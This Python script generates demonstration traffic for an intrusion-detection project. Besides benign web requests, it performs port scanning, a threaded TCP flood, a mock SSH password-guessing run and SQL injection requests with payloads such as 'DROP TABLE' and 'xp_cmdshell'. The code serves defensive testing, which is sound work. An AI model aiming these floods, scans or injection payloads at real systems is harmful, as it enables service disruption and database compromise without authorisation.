"""
Network Traffic & Attack Generator for Multi-PC Demonstration
Project: AI Cyber Defense: Intrusion Detection & Autonomous Response

Run this script on Machine B (Attacker / Client Laptop) to send real live network
flows to Machine A (Defender IP running live_sensor.py or predict.py).

Usage:
    python tools/attacker_sim.py --target 192.168.1.31 --mode benign
    python tools/attacker_sim.py --target 192.168.1.31 --mode portscan
    python tools/attacker_sim.py --target 192.168.1.31 --mode ddos --rate 50
    python tools/attacker_sim.py --target 192.168.1.31 --mode ssh-patator
    python tools/attacker_sim.py --target 192.168.1.31 --mode sqli
"""

import sys
import time
import socket
import argparse
import urllib.request
from concurrent.futures import ThreadPoolExecutor


def send_benign_traffic(target: str, count: int = 5):
    """Simulates realistic human web browsing."""
    print(f"\n[+] [BENIGN SIMULATION] Sending normal web browsing traffic to http://{target}:80 ...")
    for i in range(count):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3.0)
            s.connect((target, 80))
            request = f"GET / HTTP/1.1\r\nHost: {target}\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\nAccept: text/html\r\nConnection: close\r\n\r\n"
            s.sendall(request.encode())
            resp = s.recv(1024)
            s.close()
            print(f"  [{i+1}/{count}] Normal Web Request completed ({len(resp)} bytes returned).")
            time.sleep(1.2)  # Normal human reading delay
        except Exception as e:
            print(f"  [{i+1}/{count}] Connection error: {e}")
            time.sleep(1.0)
    print("[OK] Benign browsing session ended.\n")


def send_portscan(target: str):
    """Simulates rapid network reconnaissance scanning."""
    ports = [21, 22, 23, 25, 53, 80, 110, 443, 3306, 4444, 8080, 8888, 9999]
    print(f"\n[!] [PORTSCAN ATTACK] Rapidly scanning {len(ports)} ports on {target} ...")
    for p in ports:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.15)  # Microsecond timeout typical of Nmap fast scan
            res = s.connect_ex((target, p))
            s.close()
            status = "OPEN" if res == 0 else "CLOSED/FILTERED"
            print(f"  -> Probed Port {p:5d} : {status}")
            time.sleep(0.01)  # 10ms microsecond delay typical of scanner tools
        except Exception:
            pass
    print("[OK] PortScan sequence completed.\n")


def send_ddos_flood(target: str, rate: int = 40, duration_sec: int = 4):
    """Simulates high-rate TCP volumetric flood attack (DDoS LOIC style)."""
    print(f"\n[!] [DDOS ATTACK] Blasting high-frequency TCP flood packets to {target}:80 ...")
    t_end = time.time() + duration_sec
    sent_count = 0

    def single_probe():
        nonlocal sent_count
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.3)
            s.connect((target, 80))
            # Send flood payload and close abruptly without full HTTP completion
            payload = b"X" * 1024
            s.sendall(payload)
            s.close()
            sent_count += 1
        except Exception:
            pass

    with ThreadPoolExecutor(max_workers=20) as executor:
        while time.time() < t_end:
            futures = [executor.submit(single_probe) for _ in range(rate // 5)]
            for f in futures:
                f.result()
            time.sleep(0.05)

    print(f"[OK] DDoS flood ended. Total packets blasted: {sent_count}\n")


def send_ssh_bruteforce(target: str, attempts: int = 8):
    """Simulates automated credential guessing on Port 22 (SSH-Patator)."""
    print(f"\n[!] [SSH BRUTE-FORCE ATTACK] Launching repetitive password attempts on {target}:22 ...")
    fake_passwords = ["admin", "root", "toor", "123456", "password", "administrator", "guest", "ubuntu"]
    for i, pwd in enumerate(fake_passwords[:attempts]):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            s.connect((target, 22))
            banner = s.recv(256)
            # Send raw SSH authentication packet attempt
            ssh_payload = f"SSH-2.0-Putty_Release_0.78\r\nAUTH root:{pwd}\r\n".encode()
            s.sendall(ssh_payload)
            s.close()
            print(f"  [Attempt {i+1}/{attempts}] Injected credential payload 'root:{pwd}'")
            time.sleep(0.2)
        except Exception as e:
            print(f"  [Attempt {i+1}] Error: {e}")
    print("[OK] SSH brute-force attack completed.\n")


def send_sql_injection(target: str, count: int = 4):
    """Simulates SQL injection malicious payloads targeting web applications."""
    print(f"\n[!] [WEB ATTACK SQL INJECTION] Injecting SQLi exploitation payloads into {target}:80 ...")
    payloads = [
        "admin' OR '1'='1",
        "' UNION SELECT null, username, password FROM users--",
        "1; DROP TABLE logs--",
        "' OR 1=1; EXEC xp_cmdshell('whoami')--"
    ]
    for i, sqli in enumerate(payloads[:count]):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2.0)
            s.connect((target, 80))
            encoded_sqli = urllib.parse.quote(sqli)
            request = f"GET /login?user={encoded_sqli} HTTP/1.1\r\nHost: {target}\r\nConnection: close\r\n\r\n"
            s.sendall(request.encode())
            resp = s.recv(512)
            s.close()
            print(f"  [Payload {i+1}] Injected: {sqli}")
            time.sleep(0.5)
        except Exception as e:
            print(f"  [Payload {i+1}] Error: {e}")
    print("[OK] SQL Injection test completed.\n")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Multi-PC Live Traffic Generator")
    parser.add_argument("--target", default="127.0.0.1", help="Target IP of Machine A (e.g. 192.168.1.31)")
    parser.add_argument("--mode", default="portscan", choices=["benign", "portscan", "ddos", "ssh-patator", "sqli", "all"], help="Traffic mode to generate")
    parser.add_argument("--rate", type=int, default=50, help="Packet flood rate for DDoS")
    args = parser.parse_args()

    print("=" * 70)
    print("🚀  AI CYBER DEFENSE: MULTI-PC LIVE TRAFFIC GENERATOR")
    print("=" * 70)
    print(f"Target Defender IP : {args.target}")
    print(f"Selected Mode      : {args.mode.upper()}")
    print("=" * 70)

    if args.mode == "benign":
        send_benign_traffic(args.target)
    elif args.mode == "portscan":
        send_portscan(args.target)
    elif args.mode == "ddos":
        send_ddos_flood(args.target, rate=args.rate)
    elif args.mode == "ssh-patator":
        send_ssh_bruteforce(args.target)
    elif args.mode == "sqli":
        send_sql_injection(args.target)
    elif args.mode == "all":
        send_benign_traffic(args.target, count=2)
        send_portscan(args.target)
        send_ssh_bruteforce(args.target, attempts=4)
        send_ddos_flood(args.target, rate=30, duration_sec=3)
